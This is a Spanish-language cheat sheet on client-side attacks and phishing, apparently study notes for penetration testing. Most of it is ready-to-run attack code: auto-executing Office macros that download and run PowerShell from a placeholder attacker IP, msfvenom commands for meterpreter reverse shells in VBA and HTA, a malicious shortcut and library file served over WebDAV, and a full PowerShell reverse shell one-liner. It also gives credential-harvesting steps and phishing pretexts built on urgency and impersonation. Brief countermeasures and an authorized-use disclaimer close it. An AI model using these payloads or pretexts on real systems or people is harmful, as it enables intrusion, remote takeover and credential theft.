# Client-Side Attacks && Phishing

### RECONOCIMIENTO

#### Google dorks (documentos públicos)

```
site:example.com filetype:pdf
site:example.com filetype:docx
site:example.com filetype:xlsx
site:example.com filetype:pdf "sucursal norte"
```

#### Metadatos (exiftool)

```
exiftool documento.pdf
exiftool *.pdf | grep -i "creator\|producer\|software"
```

#### Emails / empleados (theHarvester)

```
theHarvester -d example.com -b all
theHarvester -d example.com -b linkedin
theHarvester -d example.com -b google -l 500
```

***

### FINGERPRINTING (huella del cliente)

#### Canarytokens

```
1. Ir a https://canarytokens.org
2. Generar un token tipo "Web bug / URL token"
3. Enviar el enlace al objetivo
4. Al abrirlo: se obtiene IP, navegador y sistema operativo
```

***

### MARK OF THE WEB (MOTW)

```
- Todo archivo descargado de internet se marca con MOTW.
- Office lo abre en Vista Protegida (sin edición ni macros).
- La víctima debe pulsar "Habilitar edición" y "Habilitar contenido".
- Técnica: señuelo que difumina el documento y pide "desbloquear".

# Ver el MOTW en un archivo (PowerShell)
Get-Content archivo.docx -Stream Zone.Identifier
```

***

### MACROS DE OFFICE (VBA)

#### Macro básica (ejecuta al abrir)

```vba
Sub AutoOpen()
    MyMacro
End Sub

Sub Document_Open()
    MyMacro
End Sub

Sub MyMacro()
    CreateObject("Wscript.Shell").Run "cmd.exe /c calc.exe"
End Sub
```

#### Descargar y ejecutar un payload

```vba
Sub MyMacro()
    Dim cmd As String
    cmd = "powershell -nop -w hidden -c ""IEX(New-Object Net.WebClient)." & _
          "DownloadString('http://TU-IP/shell.ps1')"""
    CreateObject("Wscript.Shell").Run cmd, 0
End Sub
```

#### Generar la macro con msfvenom

```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=TU-IP LPORT=4444 -f vba
```

***

### ATAQUES HTA

```
# Generar el HTA
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=TU-IP LPORT=4444 -f hta-psh -o evil.hta

# Servirlo
python3 -m http.server 80

# La víctima abre:
http://TU-IP/evil.hta     (lo ejecuta mshta.exe)
```

***

### WINDOWS LIBRARY FILES (.Library-ms)

#### Archivo de librería (apunta al WebDAV)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
 <name>@windows.storage.dll,-34582</name>
 <version>6</version>
 <isLibraryPinned>true</isLibraryPinned>
 <iconReference>imageres.dll,-1003</iconReference>
 <templateInfo><folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType></templateInfo>
 <searchConnectorDescriptionList>
  <searchConnectorDescription>
   <isDefaultSaveLocation>true</isDefaultSaveLocation>
   <isSupported>false</isSupported>
   <simpleLocation>
    <url>http://TU-IP</url>
   </simpleLocation>
  </searchConnectorDescription>
 </searchConnectorDescriptionList>
</libraryDescription>
```

#### Acceso directo malicioso (.lnk) en el WebDAV

```
Target:   powershell.exe
Argumentos:
  -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://TU-IP/shell.ps1')"
```

#### Servidor WebDAV

```
pip install wsgidav
wsgidav --host=0.0.0.0 --port=80 --root=/home/kali/webdav --auth=anonymous
```

***

### LISTENERS (recibir la shell)

#### netcat

```
nc -lvnp 4444
```

#### Metasploit multi/handler

```
msfconsole -q
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST TU-IP
set LPORT 4444
run
```

***

### REVERSE SHELL EN POWERSHELL

```powershell
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('TU-IP',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}"
```

***

### SOCIAL-ENGINEER TOOLKIT (SET)

```
sudo setoolkit

# 1) Social-Engineering Attacks
# 2) Website Attack Vectors
# 3) Credential Harvester Attack Method
#    -> clona un login y captura credenciales
```

***

### SERVIR ARCHIVOS

```
# HTTP
python3 -m http.server 80

# SMB (para payloads / recoger datos)
impacket-smbserver share ./ -smb2support
```

***

### PRETEXTO DE PHISHING

```
- Urgencia:   "tu cuenta será suspendida", "factura vencida"
- Autoridad:  suplantar RR.HH., IT o un directivo
- Contexto:   personalizar con datos del reconocimiento
- Confianza:  dominios parecidos (typosquatting), firmas corporativas
```

***

### CONTRAMEDIDAS

```
- Bloquear macros de internet por GPO (recomendación de Microsoft)
- Respetar MOTW / Vista Protegida; no habilitar edición sin verificar
- Filtrar adjuntos de Office y extensiones peligrosas en el correo
- Concienciación: reconocer pretextos y señuelos
- EDR / antivirus con detección por comportamiento
- Mínimo privilegio para limitar el impacto
```

***

> Uso exclusivo en entornos y engagements autorizados.\
> Sustituye TU-IP, LPORT y example.com por los valores de tu laboratorio.

